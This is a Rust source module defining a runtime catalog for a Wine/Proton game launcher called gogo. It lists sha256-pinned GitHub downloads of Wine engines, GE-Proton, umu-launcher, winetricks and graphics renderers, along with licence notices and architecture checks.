//! Runtime catalog (design 12 §3): entries are **data + live probes**, never
//! code paths. Every downloadable entry is re-probed at use time — dead
//! upstreams stay as legible tombstones instead of mystery 404s (docs/15 §1,
//! decision D1). gogo downloads only license-clean entries; GPTK is
//! consent-gated (D9) and never redistributed in gogo's own artifacts.

use serde_json::Value;
use std::time::Duration;

use super::error::MacAppError;

/// GitHub REST root (injectable so tests run against wiremock).
pub const GITHUB_API: &str = "https://api.github.com";

const UA: &str = concat!("gogo/", env!("CARGO_PKG_VERSION"), " (runtime catalog)");

/// Entry kind: a Wine runtime, a tool provisioned alongside one, or a
/// renderer payload.
pub enum Kind {
    Wine,
    /// A tool payload; `payload` names the file that proves the extract
    /// (design 13 D2: the `winetricks` script; umu's `umu-run` zipapp).
    /// `notice`: extra licence text for the store's `NOTICES.txt`.
    /// `runtimes`: for umu, the Steam runtime appids (a Proton build's
    /// `require_tool_appid`) its pin maps to a container (design 18 §2.1,
    /// R2); empty for any other tool.
    Tool {
        payload: &'static str,
        notice: Option<&'static str>,
        runtimes: &'static [&'static str],
    },
    /// A renderer (design 16 decisions 3 and 6), stored as downloaded under
    /// `renderers/<id>/<ver>/<arch>/`. `payload` proves the extract like a
    /// tool's. `overlay`: it replaces Wine builtins and is installed as a
    /// derived runtime (DXMT, D3DMetal); otherwise it goes into the game
    /// dir (cnc-ddraw). `subdir`: only this directory of the archive is the
    /// renderer (D3DMetal inside the Sikarugir Template). `notice`: extra
    /// licence text for the store's `NOTICES.txt` and the bundles that use
    /// it.
    Renderer {
        payload: &'static str,
        overlay: bool,
        subdir: Option<&'static str>,
        notice: Option<&'static str>,
    },
    /// A Proton build for the Linux lane (design 18 §1, §2.2), stored under
    /// `runtimes/<id>/<ver>/<arch>/` as unpacked (the archive's top dir
    /// kept, as for Wine), or in a shared `compatibilitytools.d`.
    /// `appid`: its `toolmanifest.vdf` `require_tool_appid`, checked at
    /// install and against the umu pin's list by a unit test (R2).
    /// `sha512`: the release's `.sha512sum` asset, checked against the
    /// download beside the sha256 pin (GitHub's asset digest).
    Proton {
        appid: &'static str,
        sha512: &'static str,
    },
}

/// Static claim about an entry; the live probe refines availability.
pub enum Status {
    /// Downloadable, license-clean.
    Available,
    /// Download gated behind explicit consent (GPTK / Apple EULA — D9;
    /// D3DMetal — `[mac_app] d3dmetal`, #71).
    ConsentRequired,
    /// Tool provisioning (design 12 §8) — lands with the shims phase.
    Tool,
    /// Upstream gone — tombstone; cached copies remain usable.
    Gone {
        since: &'static str,
        story: &'static str,
    },
}

impl Status {
    /// Stable name for `--json` output.
    pub fn key(&self) -> &'static str {
        match self {
            Status::Available => "available",
            Status::ConsentRequired => "consent",
            Status::Tool => "tool",
            Status::Gone { .. } => "gone",
        }
    }
}

/// How the artifact is discovered.
pub enum Discovery {
    /// GitHub releases: assets matched by prefix/suffix — tags may carry `_N`
    /// suffixes (`11.0_1`), which the match tolerates (docs/15 §8.2).
    GitHubReleases {
        repo: &'static str,
        asset_prefix: &'static str,
        asset_suffix: &'static str,
    },
    /// One exact asset, pinned by sha256 (docs/19 §6.1). Sikarugir publishes
    /// every engine under a single `v1.0` release, so neither the tag nor
    /// "latest" says anything about the version: the asset name does.
    Pinned(PinnedAsset),
    /// One file of a repository at a tag, pinned by sha256 (#106). For
    /// projects whose releases carry no binary asset: Winetricks uploads
    /// only `<tag>.tar.gz.asc` since 20220411, signing GitHub's generated
    /// source archive, which is not byte-stable. A file at a tag is: the
    /// raw download is the git blob itself.
    PinnedFile(PinnedFile),
}

/// An exact GitHub release asset and the sha256 gogo expects. GitHub's own
/// asset digest, when present, must agree with it.
pub struct PinnedAsset {
    pub repo: &'static str,
    pub tag: &'static str,
    pub asset: &'static str,
    /// The store version this asset installs as (`runtimes/<id>/<version>`).
    pub version: &'static str,
    pub sha256: &'static str,
}

/// A repository file at a tag and the digests gogo expects. `git_sha` is
/// the blob id the contents API reports for it, checked at probe time (as
/// a release asset's digest is); `sha256` checks the download.
pub struct PinnedFile {
    pub repo: &'static str,
    pub tag: &'static str,
    /// Path inside the repository; its file name is the payload's.
    pub path: &'static str,
    /// The store version this file installs as (`runtimes/<id>/<version>`).
    pub version: &'static str,
    pub git_sha: &'static str,
    pub sha256: &'static str,
}

impl Discovery {
    /// The one version a pinned entry installs; `None` for a release feed.
    pub fn pinned_version(&self) -> Option<&'static str> {
        match self {
            Discovery::GitHubReleases { .. } => None,
            Discovery::Pinned(pin) => Some(pin.version),
            Discovery::PinnedFile(pin) => Some(pin.version),
        }
    }
}

/// The dylib closure an engine is not standalone without (#62): the
/// top-level `*.dylib` files (and their symlinks) under `dir` inside `asset`,
/// installed as `runtimes/<id>/<ver>/Frameworks/`. Frameworks bundles
/// (`GStreamer.framework`, …) under `dir` are left out.
pub struct FrameworksSet {
    pub asset: PinnedAsset,
    pub dir: &'static str,
    /// `(file-name prefix, component and licence)`, for the store entry's
    /// `NOTICES.txt` and the bundles that use it. gogo downloads these on the
    /// user's machine; it doesn't redistribute them.
    pub notices: &'static [(&'static str, &'static str)],
}

/// An OS gogo runs on (design 18 §6). No Windows (AGENTS.md scope).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Os {
    Macos,
    Linux,
}

impl Os {
    /// The OS this gogo was built for.
    pub fn current() -> Os {
        if cfg!(target_os = "linux") {
            Os::Linux
        } else {
            Os::Macos
        }
    }

    /// Stable name for `--json` output.
    pub fn key(self) -> &'static str {
        match self {
            Os::Macos => "macos",
            Os::Linux => "linux",
        }
    }

    pub fn label(self) -> &'static str {
        match self {
            Os::Macos => "macOS",
            Os::Linux => "Linux",
        }
    }
}

/// `os` of an entry for the Mac only.
const MACOS: &[Os] = &[Os::Macos];

/// One catalog entry (design 12 §3 schema, trimmed to v1 needs).
pub struct CatalogEntry {
    pub id: &'static str,
    /// The OSes it installs on (design 18 §6). Stated on every entry: an
    /// implicit default would let a Linux entry that forgot it pass as a
    /// Mac one.
    pub os: &'static [Os],
    pub kind: Kind,
    pub status: Status,
    pub discovery: Option<Discovery>,
    pub license: &'static str,
    /// May gogo redistribute this inside produced artifacts? (GPTK: never.)
    pub redistributable: bool,
    pub min_macos: Option<&'static str>,
    /// What the entry's code runs as; `None`: arch-independent (a script).
    pub arch: Option<Arch>,
    /// Used in place from the store, as its vendor shipped it: never
    /// copied into a bundle (`--portable`), cloned into a derived runtime
    /// or re-signed. An entitlement-signed ARM64 engine (docs/19 §7.2)
    /// stops working once re-signed; GPTK is kept as shipped too.
    pub vendor_signed: bool,
    pub note: &'static str,
    /// Engines that need a dylib set beside them (`Frameworks/`).
    pub frameworks: Option<FrameworksSet>,
}

impl CatalogEntry {
    /// Does this entry's code need Rosetta 2 on Apple Silicon?
    pub fn needs_rosetta(&self) -> bool {
        self.arch.is_some_and(Arch::needs_rosetta)
    }

    /// `arch` for menus and listings.
    pub fn arch_label(&self) -> &'static str {
        self.arch.map_or("any", Arch::label)
    }

    /// [`Self::arch_label`] as `os` sees it: a Mac x86_64 build (a Windows
    /// DLL like cnc-ddraw's) is plain x86_64 on Linux, no Rosetta.
    pub fn arch_label_on(&self, os: Os) -> &'static str {
        match (self.arch, os) {
            (Some(Arch::X86_64Rosetta), Os::Linux) => Arch::X86_64.label(),
            _ => self.arch_label(),
        }
    }

    /// Does it install on `os`?
    pub fn runs_on_os(&self, os: Os) -> bool {
        self.os.contains(&os)
    }

    /// Refuse an entry for another OS, saying which it is for.
    pub fn check_os(&self, os: Os) -> Result<(), String> {
        if self.runs_on_os(os) {
            return Ok(());
        }
        let on: Vec<&str> = self.os.iter().map(|o| o.label()).collect();
        Err(format!(
            "{} is for {} only: it doesn't install on {}",
            self.id,
            on.join(" and "),
            os.label()
        ))
    }
}

/// The architecture an entry's code runs as (#82, docs/19 §6.1, §7). Every
/// entry is x86_64 under Rosetta today; an ARM64 Wine (+ FEX) runtime and
/// ARM64EC renderer builds are new catalog entries, not a redesign.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Arch {
    /// x86_64 Mach-O: native on an Intel Mac, Rosetta 2 on Apple Silicon.
    X86_64Rosetta,
    /// A native arm64 runtime.
    Arm64,
    /// ARM64EC Windows code: a renderer build for an `Arm64` runtime.
    Arm64ec,
    /// A Linux x86_64 build (design 18 §6).
    X86_64,
    /// A Linux aarch64 build.
    Aarch64,
}

impl Arch {
    /// The `<arch>` level of `renderers/<id>/<ver>/<arch>/` (design 16).
    pub fn dir(self) -> &'static str {
        match self {
            Arch::X86_64Rosetta => "x86_64",
            Arch::Arm64 => "arm64",
            Arch::Arm64ec => "arm64ec",
            Arch::X86_64 => "x86_64",
            Arch::Aarch64 => "aarch64",
        }
    }

    pub fn label(self) -> &'static str {
        match self {
            Arch::X86_64Rosetta => "x86_64 (Rosetta 2 on Apple Silicon)",
            Arch::Arm64 => "arm64",
            Arch::Arm64ec => "arm64ec",
            Arch::X86_64 => "x86_64",
            Arch::Aarch64 => "aarch64",
        }
    }

    pub fn needs_rosetta(self) -> bool {
        self == Arch::X86_64Rosetta
    }

    /// Can a renderer built for `self` run in a runtime of `runtime`?
    /// x86_64 with x86_64; an arm64 runtime takes arm64 or ARM64EC builds.
    /// A renderer is Windows code, so a Mac x86_64 build (cnc-ddraw, the
    /// same entry on both OSes) renders for a Linux x86_64 runtime too.
    pub fn renders_for(self, runtime: Arch) -> bool {
        match runtime {
            Arch::X86_64Rosetta => self == Arch::X86_64Rosetta,
            Arch::X86_64 => matches!(self, Arch::X86_64Rosetta | Arch::X86_64),
            Arch::Arm64 | Arch::Arm64ec => matches!(self, Arch::Arm64 | Arch::Arm64ec),
            Arch::Aarch64 => {
                matches!(self, Arch::Arm64 | Arch::Arm64ec | Arch::Aarch64)
            }
        }
    }
}

/// The Mac gogo runs on, as far as runtime arch goes.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum HostArch {
    Intel,
    AppleSilicon { rosetta: bool },
}

/// What [`runs_on`] says for an x86_64 runtime on an Apple Silicon Mac
/// without Rosetta: said up front instead of a dyld "bad CPU type".
pub const NO_ROSETTA: &str = "Rosetta-only runtime on a Mac without Rosetta: install it with \
     `softwareupdate --install-rosetta --agree-to-license`";

/// Does a runtime of `arch` run on `host`?
pub fn runs_on(arch: Arch, host: HostArch) -> Result<(), String> {
    if matches!(arch, Arch::X86_64 | Arch::Aarch64) {
        return Err(format!(
            "{} Linux build: it doesn't run on a Mac",
            arch.dir()
        ));
    }
    match (arch.needs_rosetta(), host) {
        (true, HostArch::AppleSilicon { rosetta: false }) => Err(NO_ROSETTA.into()),
        (false, HostArch::Intel) => Err(format!(
            "{} runtime on an Intel Mac: it runs on Apple Silicon only",
            arch.dir()
        )),
        _ => Ok(()),
    }
}

/// The arch of a runtime reference (`<id>/<ver>`, a derived `<ver>+…` one,
/// `path:<dir>`, or a bare catalog id). A host Wine (`path:`, brew) is
/// x86_64: every macOS Wine build is today.
pub fn runtime_arch(r: &str) -> Arch {
    r.split('/')
        .next()
        .filter(|_| !r.starts_with("path:"))
        .and_then(find)
        .and_then(|e| e.arch)
        .unwrap_or(Arch::X86_64Rosetta)
}

/// Refuse a renderer whose build doesn't match the runtime's arch.
pub fn check_renderer_arch(runtime: Arch, renderer: &CatalogEntry) -> Result<(), String> {
    match renderer.arch {
        Some(a) if !a.renders_for(runtime) => Err(format!(
            "renderer {} is built for {}, the runtime is {}: pick a {} build of it or \
             another runtime",
            renderer.id,
            a.dir(),
            runtime.dir(),
            runtime.dir()
        )),
        _ => Ok(()),
    }
}

/// The default runtime track (docs/19 §6.1, #62): the CrossOver-source
/// engine, CX 26.3 since its host pass (docs/20 §3.4, #83). `winecx` (CX
/// 24.0.7) stays as the rollback, `wine-staging` as the alternate.
pub const DEFAULT_RUNTIME: &str = "winecx26";

/// Catalog engines built from CodeWeavers' CrossOver sources (docs/19 §6.1,
/// docs/20). Their `wine --version` doesn't always say so: Highball's CX 26.3
/// build reports a bare `wine-11.0`, the same as WineHQ's.
const CX_LINEAGE: &[&str] = &["winecx", "winecx26"];

/// The repository that builds `id`'s CrossOver-source engine; `None` when
/// `id` isn't one.
pub fn crossover_build(id: &str) -> Option<&'static str> {
    if !CX_LINEAGE.contains(&id) {
        return None;
    }
    match find(id)?.discovery {
        Some(Discovery::Pinned(ref pin)) => Some(pin.repo),
        _ => None,
    }
}

/// Licence notes for the Sikarugir Template `Frameworks/` dylibs (Template
/// ships none of its own). Matched by file-name prefix, longest first.
const CX_FRAMEWORKS_NOTICES: &[(&str, &str)] = &[
    (
        "libMoltenVK",
        "MoltenVK — Apache-2.0 (KhronosGroup/MoltenVK)",
    ),
    ("libMVK", "MoltenVK — Apache-2.0 (KhronosGroup/MoltenVK)"),
    (
        "libvulkan_kosmickrisp",
        "KosmicKrisp Vulkan driver (Mesa) — MIT",
    ),
    (
        "libvulkan",
        "Vulkan loader — Apache-2.0 (KhronosGroup/Vulkan-Loader)",
    ),
    ("libSDL", "SDL — zlib (libsdl.org)"),
    ("libbrotli", "Brotli — MIT (google/brotli)"),
    ("libbz2", "bzip2 — bzip2 licence (sourceware.org/bzip2)"),
    (
        "libcharset",
        "libcharset (GNU libiconv) — LGPL-2.1-or-later",
    ),
    ("libiconv", "GNU libiconv — LGPL-2.1-or-later"),
    ("libexslt", "libxslt/libexslt — MIT (gnome.org)"),
    ("libxslt", "libxslt — MIT (gnome.org)"),
    ("libxml2", "libxml2 — MIT (gnome.org)"),
    ("libffi", "libffi — MIT"),
    (
        "libfreetype",
        "FreeType — FreeType License (FTL) or GPL-2.0, at the user's choice",
    ),
    ("libgmpxx", "GNU MP — LGPL-3.0-or-later or GPL-2.0-or-later"),
    ("libgmp", "GNU MP — LGPL-3.0-or-later or GPL-2.0-or-later"),
    (
        "libgnutls-openssl",
        "GnuTLS OpenSSL compatibility layer — GPL-3.0-or-later",
    ),
    ("libgnutls", "GnuTLS — LGPL-2.1-or-later"),
    (
        "libhogweed",
        "Nettle (hogweed) — LGPL-3.0-or-later or GPL-2.0-or-later",
    ),
    (
        "libnettle",
        "Nettle — LGPL-3.0-or-later or GPL-2.0-or-later",
    ),
    ("libicu", "ICU — Unicode License v3 (unicode-org/icu)"),
    ("libidn2", "libidn2 — LGPL-3.0-or-later or GPL-2.0-or-later"),
    ("libinotify", "libinotify-kqueue — MIT"),
    ("libintl", "GNU gettext libintl — LGPL-2.1-or-later"),
    ("liblz4", "LZ4 library — BSD-2-Clause"),
    ("liblzma", "XZ Utils liblzma — 0BSD"),
    ("libp11-kit", "p11-kit — BSD-3-Clause"),
    ("p11-kit", "p11-kit — BSD-3-Clause"),
    ("libpcap", "libpcap — BSD-3-Clause (tcpdump.org)"),
    ("libpng", "libpng — libpng License"),
    ("libtasn1", "GNU libtasn1 — LGPL-2.1-or-later"),
    (
        "libunistring",
        "GNU libunistring — LGPL-3.0-or-later or GPL-2.0-or-later",
    ),
    ("libz.", "zlib — zlib License"),
    ("libzstd", "Zstandard — BSD-3-Clause or GPL-2.0"),
];

/// The Sikarugir Template that winecx's and winecx26's `Frameworks/` and D3DMetal
/// come from. Upstream deletes old files from this release, so the pin has to move
/// when they do (#1188): with it [`CX_FRAMEWORKS`]'s `dir`, [`D3DMETAL_SUBDIR`] and
/// the D3DMetal version, which is the renderer's version in the store.
const TEMPLATE: PinnedAsset = PinnedAsset {
    repo: "Sikarugir-App/Template",
    tag: "v1.0",
    asset: "Template-1.0.31.tar.xz",
    version: "1.0.31",
    sha256: "39f8d3ee1bfbb6f106cddef7a6106159b49d4ac5427e7f138f1284e7091a81f5",
};

/// The dylibs of [`TEMPLATE`] beside both CrossOver-source engines. An engine keeps
/// its own version when they change: an installed one stays as it is.
const CX_FRAMEWORKS: FrameworksSet = FrameworksSet {
    asset: TEMPLATE,
    dir: "Template-1.0.31.app/Contents/Frameworks",
    notices: CX_FRAMEWORKS_NOTICES,
};

static ENTRIES: &[CatalogEntry] = &[
    CatalogEntry {
        id: "winecx26",
        os: MACOS,
        kind: Kind::Wine,
        status: Status::Available,
        // highball-engine publishes every build as its own release; the
        // `.tar.gz.sha256` beside it agrees with this digest.
        discovery: Some(Discovery::Pinned(PinnedAsset {
            repo: "gauthierpiarrette/highball-engine",
            tag: "engine-wine-11.0-20261014T003801Z-0024-app-packages-0023-spatial-mixer",
            asset: "engine-wine-11.0-20261014T003801Z-0024-app-packages-0023-spatial-mixer.tar.gz",
            version: "26.3-20261014",
            sha256: "1d1a130c0108a4bbb88cd289c3c313292868c3b84010eb315801eba43026e3e8",
        })),
        license: "LGPL-2.1-or-later (Wine; CrossOver 26.3 sources by CodeWeavers, patches and \
                  build by Highball/highball-engine)",
        redistributable: true,
        min_macos: Some("14.0"),
        arch: Some(Arch::X86_64Rosetta),
        vendor_signed: false,
        note: "the default: CrossOver-26.3-source engine (Wine 11.0) \
               + 24 Highball patches, new-style WoW64. Host-passed on DXMT, D3DMetal, \
               OpenGL and installer-lane Pharaoh",
        frameworks: Some(CX_FRAMEWORKS),
    },
    CatalogEntry {
        id: "winecx",
        os: MACOS,
        kind: Kind::Wine,
        status: Status::Available,
        discovery: Some(Discovery::Pinned(PinnedAsset {
            repo: "Sikarugir-App/Engines",
            tag: "v1.0",
            asset: "WS12WineCX24.0.7_7.tar.xz",
            version: "24.0.7_7",
            sha256: "203f9e9fd6c2cc77e6525d798a434ced326145db34a356355e05659d3445fd1c",
        })),
        license: "LGPL-2.1 (Wine; CrossOver 24.0.7 sources by CodeWeavers, built by Gcenx/Sikarugir)",
        redistributable: true,
        min_macos: None,
        arch: Some(Arch::X86_64Rosetta),
        vendor_signed: false,
        note: "the previous default, to roll back to: CrossOver-24-source engine \
               (Wine 9.0). Runs 32-bit Inno installers, usable OpenGL, FreeType from \
               its own Frameworks/",
        frameworks: Some(CX_FRAMEWORKS),
    },
    CatalogEntry {
        id: "wine-staging",
        os: MACOS,
        kind: Kind::Wine,
        status: Status::Available,
        discovery: Some(Discovery::GitHubReleases {
            repo: "Gcenx/macOS_Wine_builds",
            asset_prefix: "wine-staging-",
            asset_suffix: "-osx64.tar.xz",
        }),
        license: "LGPL-2.1 (Wine)",
        redistributable: true,
        min_macos: None,
        arch: Some(Arch::X86_64Rosetta),
        vendor_signed: false,
        note: "alternate track (the default is winecx) — gaming patches; gecko+mono bundled. Live                2026-10-19: 32-bit GOG installers (InnoSetup PE32) crash under                Rosetta new-WOW64 (virtual_setup_exception stack overflow); use                the GPTK lane for those",
        frameworks: None,
    },
    CatalogEntry {
        id: "wine-devel",
        os: MACOS,
        kind: Kind::Wine,
        status: Status::Available,
        discovery: Some(Discovery::GitHubReleases {
            repo: "Gcenx/macOS_Wine_builds",
            asset_prefix: "wine-devel-",
            asset_suffix: "-osx64.tar.xz",
        }),
        license: "LGPL-2.1 (Wine)",
        redistributable: true,
        min_macos: None,
        arch: Some(Arch::X86_64Rosetta),
        vendor_signed: false,
        note: "WineHQ devel train. Live 2026-10-19: 32-bit GOG installers crash                under Rosetta new-WOW64; use the GPTK lane for those",
        frameworks: None,
    },
    CatalogEntry {
        id: "wine-stable",
        os: MACOS,
        kind: Kind::Wine,
        status: Status::Available,
        discovery: Some(Discovery::GitHubReleases {
            repo: "Gcenx/macOS_Wine_builds",
            asset_prefix: "wine-stable-",
            asset_suffix: "-osx64.tar.xz",
        }),
        license: "LGPL-2.1 (Wine)",
        redistributable: true,
        min_macos: None,
        arch: Some(Arch::X86_64Rosetta),
        vendor_signed: false,
        note: "WineHQ stable train; tags may carry _N suffixes",
        frameworks: None,
    },
    CatalogEntry {
        id: "gptk",
        os: MACOS,
        kind: Kind::Wine,
        status: Status::ConsentRequired,
        discovery: Some(Discovery::GitHubReleases {
            repo: "Gcenx/game-porting-toolkit",
            asset_prefix: "game-porting-toolkit-",
            asset_suffix: ".tar.xz",
        }),
        license: "Apple evaluation EULA",
        redistributable: false,
        min_macos: Some("14.0"),
        // GPTK's Wine and D3DMetal are x86_64 (docs/19 §7.2). Used where it
        // is, as shipped: never derived (not a CrossOver-source engine),
        // never copied into a bundle (#84) or re-signed.
        arch: Some(Arch::X86_64Rosetta),
        vendor_signed: true,
        note: "D3DMetal DX11/12→Metal; consent-download (D9); never redistributed",
        frameworks: None,
    },
    CatalogEntry {
        id: "wine-crossover",
        os: MACOS,
        kind: Kind::Wine,
        status: Status::Gone {
            since: "2026-10-19",
            story: "repo + releases 404; WoW64 matured upstream, the cx-llvm toolchain \
                    bit-rotted, and the maintainer pivoted to Gcenx/macOS_Wine_builds",
        },
        discovery: None,
        license: "LGPL-2.1 (Wine)",
        redistributable: true,
        min_macos: None,
        arch: Some(Arch::X86_64Rosetta),
        vendor_signed: false,
        note: "tombstone — cached copies stay usable via `mac-app --runtime path`",
        frameworks: None,
    },
    CatalogEntry {
        id: "winetricks",
        os: MACOS,
        kind: Kind::Tool {
            payload: "winetricks",
            notice: None,
            runtimes: &[],
        },
        status: Status::Tool,
        // Releases since 20220411 carry no tarball asset (#106): the script
        // itself, at the release tag, live-checked 2026-10-23.
        discovery: Some(Discovery::PinnedFile(PinnedFile {
            repo: "Winetricks/winetricks",
            tag: "20260125",
            path: "src/winetricks",
            version: "20260125",
            git_sha: "d31a93d6ee22af49b3d42fdad99a3ce3cec76e77",
            sha256: "431f82fc74000e6c864409f1d8fb495d696c03928808e3e8acffc45179312a7b",
        })),
        license: "LGPL-2.1+",
        redistributable: true,
        min_macos: None,
        arch: None,
        vendor_signed: false,
        note: "src/winetricks at a release tag (sha256-pinned)",
        frameworks: None,
    },
    CatalogEntry {
        id: GE_PROTON,
        os: &[Os::Linux],
        kind: Kind::Proton {
            // steamrt4 (docs/21 §1.2, R1 on GE-Proton11-11); re-read from
            // the archive at install.
            appid: "4183110",
            // GE-Proton11-12-x86_64.sha512sum, read 2026-11-04.
            sha512: "2e37447902529c9fc39138dc0b3f24aed3513b59a190b825e6b4a668e49e2033\
                     bdf6b8a7998e8686e067bbb3f61f3a6633e2408f0cc96f6dad983bd18e2db31e",
        },
        status: Status::Available,
        // The newest release on 2026-11-04 (published 2026-11-03),
        // 566,859,228 B; the pin is GitHub's asset digest. The archive's top
        // dir is `GE-Proton11-12-x86_64/`, its `version` file
        // `1793687165 GE-Proton11-12`.
        discovery: Some(Discovery::Pinned(PinnedAsset {
            repo: "GloriousEggroll/proton-ge-custom",
            tag: "GE-Proton11-12",
            asset: "GE-Proton11-12-x86_64.tar.gz",
            version: "GE-Proton11-12",
            sha256: "0595159e417c3dbbfb7cc3ae0d3ed15a617cc607aa23ef756ea79029d7af5d70",
        })),
        license: "BSD-3-Clause (Proton by Valve) with LGPL-2.1 Wine and the licences of \
                  its bundled components (GE-Proton by GloriousEggroll), run as a \
                  separate program",
        redistributable: true,
        min_macos: None,
        arch: Some(Arch::X86_64),
        vendor_signed: false,
        note: "GE-Proton, run through umu-launcher: Wine + DXVK, VKD3D-Proton, D7VK \
               and protonfixes. About 1.5 GB unpacked",
        frameworks: None,
    },
    CatalogEntry {
        id: UMU,
        os: &[Os::Linux],
        kind: Kind::Tool {
            payload: "umu-run",
            notice: Some(UMU_NOTICE),
            // RUNTIME_VERSIONS in umu/umu_runtime.py at the 1.4.4 tag:
            // soldier, sniper, steamrt4, steamrt4-arm64.
            runtimes: &["1391110", "1628350", "4183110", "4185400"],
        },
        status: Status::Tool,
        // The release zipapp (design 18 §2.1): `umu/umu-run`, a Python
        // zipapp that vendors its dependencies. 430,080 B; the pin is
        // GitHub's asset digest, re-checked against the download 2026-11-04.
        discovery: Some(Discovery::Pinned(PinnedAsset {
            repo: "Open-Wine-Components/umu-launcher",
            tag: "1.4.4",
            asset: "umu-launcher-1.4.4-zipapp.tar",
            version: "1.4.4",
            sha256: "eb590691841f7fad3fc3ad8fd5db4ccb87849fe7948e62b28ece7a4ee48cc851",
        })),
        license: "GPL-3.0 (umu-launcher by Open-Wine-Components), run as a separate program",
        redistributable: true,
        min_macos: None,
        // Python, so arch-independent code; but umu itself only starts on
        // x86_64 and aarch64, and gogo's Proton lane is x86_64 first.
        arch: Some(Arch::X86_64),
        vendor_signed: false,
        note: "umu-launcher's release zipapp: runs GE-Proton in the Steam Linux \
               Runtime container, through an explicit Python >= 3.10 \
               ([linux] umu = \"zipapp\")",
        frameworks: None,
    },
    CatalogEntry {
        id: COMET,
        os: &[Os::Linux],
        kind: Kind::Tool {
            payload: "comet-x86_64-unknown-linux-gnu",
            notice: Some(COMET_NOTICE),
            runtimes: &[],
        },
        status: Status::Tool,
        // The release binary (design 23 decision 4), a bare file, 14,660,192 B.
        // The pin is GitHub's asset digest from the releases API; it has not
        // been checked against a download (the real-binary e2e, #490, does).
        discovery: Some(Discovery::Pinned(PinnedAsset {
            repo: "imLinguin/comet",
            tag: "v0.4.1",
            asset: "comet-x86_64-unknown-linux-gnu",
            version: "0.4.1",
            sha256: "868dd0b510f2c1c63a524b8e0466dd92bb2aecdb697217a690bf9effd04d3a5a",
        })),
        license: "Apache-2.0 (Comet by imLinguin), run as a separate program",
        redistributable: true,
        min_macos: None,
        arch: Some(Arch::X86_64),
        vendor_signed: false,
        note: "Comet, an open stand-in for the GOG Galaxy service, run beside a \
               game so the Galaxy SDK has a signed-in user ([linux] comet = \"fetch\")",
        frameworks: None,
    },
    CatalogEntry {
        id: "cnc-ddraw",
        os: &[Os::Macos, Os::Linux],
        kind: Kind::Renderer {
            payload: "ddraw.dll",
            overlay: false,
            subdir: None,
            notice: None,
        },
        status: Status::Available,
        // The release publishes no asset digest: the pin is the sha256 of
        // the live-proven v7.1.0.0 download (2026-10-19, re-checked 2026-10-23).
        discovery: Some(Discovery::Pinned(PinnedAsset {
            repo: "FunkyFr3sh/cnc-ddraw",
            tag: "v7.1.0.0",
            asset: "cnc-ddraw.zip",
            version: "7.1.0.0",
            sha256: "0b13ab89a64c9918189b1dadd449ef6ed3cb3b7b19cabd96d8adbd95505bb908",
        })),
        license: "MIT (Copyright (c) FunkyFr3sh and the cnc-ddraw contributors)",
        redistributable: true,
        min_macos: None,
        arch: Some(Arch::X86_64Rosetta),
        vendor_signed: false,
        note: "renderer: DirectDraw wrapper for 2D DirectDraw games, dropped \
               into the game dir with ddraw=n,b; never over a game's or recipe's own \
               ddraw.dll",
        frameworks: None,
    },
    CatalogEntry {
        id: "dxmt",
        os: MACOS,
        kind: Kind::Renderer {
            payload: "winemetal.so",
            overlay: true,
            subdir: None,
            notice: None,
        },
        status: Status::Available,
        // v0.80 ships only the builtin flavour. DXMT accepts no AI-made
        // contributions: a downloaded dependency only (docs/19 §3.2).
        discovery: Some(Discovery::Pinned(PinnedAsset {
            repo: "3Shain/dxmt",
            tag: "v0.80",
            asset: "dxmt-v0.80-builtin.tar.gz",
            version: "v0.80",
            sha256: "8f260e36b5739e68f3bad613381441385c4dc7b85b78ba8de653d5a6a264529d",
        })),
        license: "LGPL-2.1 (DXMT, https://github.com/3Shain/dxmt)",
        redistributable: true,
        min_macos: None,
        arch: Some(Arch::X86_64Rosetta),
        vendor_signed: false,
        note: "renderer: D3D10/11 to Metal. Replaces the engine's \
               d3d11/dxgi/d3d10core/winemetal, so it runs from a derived runtime; \
               needs a CrossOver-source engine (winecx) and a \
               Metal 3 GPU",
        frameworks: None,
    },
    CatalogEntry {
        id: "d3dmetal",
        os: MACOS,
        kind: Kind::Renderer {
            payload: "d3d12.so",
            overlay: true,
            subdir: Some(D3DMETAL_SUBDIR),
            notice: Some(D3DMETAL_NOTICE),
        },
        // #71: Apple's licence allows non-commercial distribution with its
        // notices, on the user's consent (`[mac_app] d3dmetal`). The
        // Template's kit (D3DMetal + its Wine-side d3d11/d3d12/dxgi) was
        // live-proven as 4.0b3 on both CX engines (docs/19 §5, docs/20:
        // Neo Cab runs); Gcenx's GPTK 3.0-3 pairs D3DMetal 3.0 with Wine
        // 7.7 builtins and is a separate runtime (`gptk`). Same asset and
        // digest as winecx's Frameworks set.
        status: Status::ConsentRequired,
        discovery: Some(Discovery::Pinned(PinnedAsset {
            version: "4.0b4",
            ..TEMPLATE
        })),
        license: "Apple Game Porting Toolkit licence (EA18380): non-commercial \
                  distribution with Apple's notices; D3DMetal.framework © Apple Inc.",
        redistributable: false,
        min_macos: Some("14.0"),
        arch: Some(Arch::X86_64Rosetta),
        vendor_signed: false,
        note: "renderer: D3D11/12 to Metal, on consent. The default for \
               64-bit Direct3D 12 games and the alternative to DXMT for 64-bit D3D11. \
               Replaces the engine's d3d11/d3d12/dxgi, so it runs from a derived runtime; \
               needs a CrossOver-source engine (winecx) and a Metal 3 GPU",
        frameworks: None,
    },
];

/// The GE-Proton catalog id (design 18 §1): the Linux lane's runtime.
pub const GE_PROTON: &str = "ge-proton";

/// The umu-launcher catalog id (design 18 §2.1).
pub const UMU: &str = "umu";

/// Comet, the Galaxy service stand-in (design 23 decision 4).
pub const COMET: &str = "comet";

/// Comet's licence note, for the store's `NOTICES.txt`.
pub const COMET_NOTICE: &str = "\
Comet (https://github.com/imLinguin/comet) is free software under the Apache
License, version 2.0. gogo downloaded its release binary unmodified from that
project's GitHub release and runs it as a separate program, beside a game;
gogo links none of its code and doesn't redistribute it. The licence text and
the source for this version are at the release tag.
";

/// umu's licence note, for the store's `NOTICES.txt`.
pub const UMU_NOTICE: &str = "\
umu-launcher (https://github.com/Open-Wine-Components/umu-launcher) is free
software under the GNU General Public License, version 3. gogo downloaded its
release zipapp unmodified from that project's GitHub release and runs it as a
separate program (`<python> umu-run ...`); gogo links none of its code and
doesn't redistribute it. The source for this version is at the release tag.
The zipapp vendors python-xlib (LGPL-2.1), urllib3, truststore and six (MIT);
their licence texts are inside it, under *.dist-info/.
";

/// The Steam runtime appids the newest umu in the catalog maps to a
/// container (design 18 §2.1, R2): a Proton build whose
/// `require_tool_appid` isn't here needs a umu bump.
